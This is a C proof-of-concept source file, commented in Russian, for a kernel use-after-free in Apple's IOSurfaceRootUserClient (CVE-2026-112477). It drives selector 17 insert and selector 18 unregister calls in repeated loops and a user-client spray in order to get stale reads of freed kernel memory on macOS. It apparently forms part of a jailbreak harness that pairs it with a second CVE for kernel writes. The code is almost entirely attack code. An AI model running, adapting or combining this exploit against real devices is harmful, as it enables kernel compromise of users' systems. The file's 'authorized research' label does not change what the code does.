// poc_112477.c — CVE-2026-112477: IOSurfaceRootUserClient UAF (sel17 INSERT / sel18 UNLINK)
//
// Демонстрирует публичную последовательность 112477 и iOS-специфику:
//   sel17 INSERT (async, 24Б {1, k0, k1}) → узел в [UC+0x188]
//   sel18 UNLINK/dereg                  → снятие записи
//   probe 17→18→17                      → на iOS запись удаляется, stale-read МЁРТВ
//
// ВАЖНО:
//  - На macOS та же последовательность даёт stale-read (freed node читается
//    через устаревшую запись).
//  - На iOS 27.0.x (24A437/24A446) sel18-dereg полностью удаляет запись ([797]);
//    повторный lookup пуст, kalloc_type-зоны закрывают reclaim type-confusion.
//  - Это НЕ write в ядро и НЕ KASLR-leak. Ограниченная kernel-запись у нас идёт
//    через CVE-2026-112705 (AVE2/NTL); см. README.
//
// Сборка под харнесс RJail26: просто добавить в build2.sh/modes.c (см. README).
// Standalone: clang -DPOC_STANDALONE poc_112477.c -framework IOKit -framework CoreFoundation
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

#ifdef POC_STANDALONE
static void (*g_log_cb)(const char *s) = NULL;
#else
extern void (*g_log_cb)(const char *s);
#endif

#define LOGF(...) do { char _b[512]; snprintf(_b, sizeof(_b), __VA_ARGS__); \
    if (g_log_cb) g_log_cb(_b); else fprintf(stderr, "%s\n", _b); } while (0)

static io_service_t g_svc = 0;
static mach_port_t g_wp = 0;

static int poc_open_root(void) {
    if (g_svc) return 0;
    g_svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                        IOServiceMatching("IOSurfaceRoot"));
    if (!g_svc) { LOGF("[112477] IOSurfaceRoot не найден"); return -1; }
    LOGF("[112477] IOSurfaceRoot service=0x%x", (unsigned)g_svc);
    return 0;
}

static int poc_wake_port(void) {
    if (g_wp) return 0;
    mach_port_t p = 0;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return -1;
    if (mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS)
        return -1;
    mach_port_limits_t lim; lim.mpl_qlimit = MACH_PORT_QLIMIT_MAX;
    mach_port_set_attributes(mach_task_self(), p, MACH_PORT_LIMITS_INFO,
                             (mach_port_info_t)&lim, MACH_PORT_LIMITS_INFO_COUNT);
    g_wp = p;
    return 0;
}

// INSERT (sel 17): async, 24Б {1, k0, k1}; k0 = (key<<32)|0xABCD
static kern_return_t poc_insert(io_connect_t uc, uint32_t key) {
    uint64_t sb[3] = { 1, ((uint64_t)key << 32) | 0xABCDull, 0xEF01 };
    uint64_t ref[1] = { 0x1122334455667788ull };
    uint32_t out = 0;
    return IOConnectCallAsyncMethod(uc, 17, g_wp, ref, 1,
        NULL, 0, sb, sizeof sb, NULL, &out, NULL, NULL);
}

// UNLINK/dereg (sel 18): async (как в публичном recipe)
static kern_return_t poc_dereg_async(io_connect_t uc) {
    uint64_t sb[3] = { 1, 0x55AA0000ull, 0xEF01 };
    uint64_t ref[1] = { 0x1122334455667788ull };
    uint32_t out = 0;
    return IOConnectCallAsyncMethod(uc, 18, g_wp, ref, 1,
        NULL, 0, sb, sizeof sb, NULL, &out, NULL, NULL);
}

// UNLINK/dereg (sel 18): sync-вариант (некоторые сборки ждут sync)
static kern_return_t poc_dereg_sync(io_connect_t uc) {
    uint64_t sb[3] = { 1, 0x55AA0000ull, 0xEF01 };
    size_t outsz = 0;
    return IOConnectCallStructMethod(uc, 18, sb, sizeof sb, NULL, &outsz);
}

static io_connect_t poc_open_uc(void) {
    io_connect_t uc = 0;
    kern_return_t kr = IOServiceOpen(g_svc, mach_task_self(), 0, &uc);
    if (kr != KERN_SUCCESS) return 0;
    return uc;
}

// ---------------------------------------------------------------------------
// nj_entry_112477_poc — основная демонстрация
// ---------------------------------------------------------------------------
int nj_entry_112477_poc(void);
int nj_entry_112477_poc(void) {
    LOGF("==================================================================");
    LOGF("CVE-2026-112477 POC: IOSurfaceRootUserClient UAF (sel17/sel18)");
    LOGF("==================================================================");
    LOGF("! только для собственных устройств (authorized research)");

    if (poc_open_root() != 0) return 1;
    if (poc_wake_port() != 0) { LOGF("[112477] wake port fail"); return 1; }

    // ---- Phase A: базовый цикл на одном UC ----
    io_connect_t uc = poc_open_uc();
    if (!uc) { LOGF("[112477] IOServiceOpen fail"); return 1; }
    LOGF("[A] uc=0x%x", (unsigned)uc);
    int base = 0x54400000;
    for (int i = 0; i < 8; i++) {
        uint32_t k = (uint32_t)(base + i * 0x10000);
        kern_return_t ri = poc_insert(uc, k);
        kern_return_t rd = poc_dereg_async(uc);
        kern_return_t rd2 = poc_dereg_sync(uc);
        LOGF("[A] key=0x%x insert=0x%x deregA=0x%x deregS=0x%x", k,
             (unsigned)ri, (unsigned)rd, (unsigned)rd2);
        usleep(2000);
    }

    // ---- Phase B: 17→18→17 (iOS: dereg удаляет запись; macOS: stale-read) ----
    LOGF("[B] probe 17→18→17 (iOS: запись удаляется → stale-read мёртв)");
    for (int i = 0; i < 8; i++) {
        uint32_t k = (uint32_t)(0x54500000 + i * 0x10000);
        kern_return_t r1 = poc_insert(uc, k);
        usleep(1000);
        kern_return_t r2 = poc_dereg_async(uc);
        usleep(1000);
        kern_return_t r3 = poc_insert(uc, k);
        usleep(1000);
        kern_return_t r4 = poc_dereg_async(uc);
        LOGF("[B] key=0x%x ins=0x%x dereg=0x%x re-ins=0x%x dereg2=0x%x %s", k,
             (unsigned)r1, (unsigned)r2, (unsigned)r3, (unsigned)r4,
             (r2 == KERN_SUCCESS) ? "(dereg ok → записи нет)" : "");
    }

    // ---- Phase C: ферма UC × insert/dereg/close (как в combo-рецепте) ----
    LOGF("[C] ферма: 32 × (open → insert → dereg → close)");
    int ok = 0, fail = 0;
    for (int i = 0; i < 32; i++) {
        io_connect_t u = poc_open_uc();
        if (!u) { fail++; continue; }
        uint32_t k = (uint32_t)(0x54600000 + i * 0x10000);
        kern_return_t ri = poc_insert(u, k);
        kern_return_t rd = poc_dereg_async(u);
        IOServiceClose(u);
        if (ri == KERN_SUCCESS) ok++; else fail++;
        (void)rd;
        usleep(1000);
    }
    LOGF("[C] insert ok=%d fail=%d", ok, fail);

    IOServiceClose(uc);
    LOGF("==================================================================");
    LOGF("ВЕРДИКТ: на iOS 27.0.x 17→18→17 НЕ оставляет живой записи — stale-read");
    LOGF("не воспроизводится. На macOS та же последовательность даёт stale-read.");
    LOGF("Запись в ядро через 112477 не получена (см. README: write = 112705).");
    LOGF("==================================================================");
    return 0;
}

#ifdef POC_STANDALONE
int main(void) { return nj_entry_112477_poc(); }
#endif
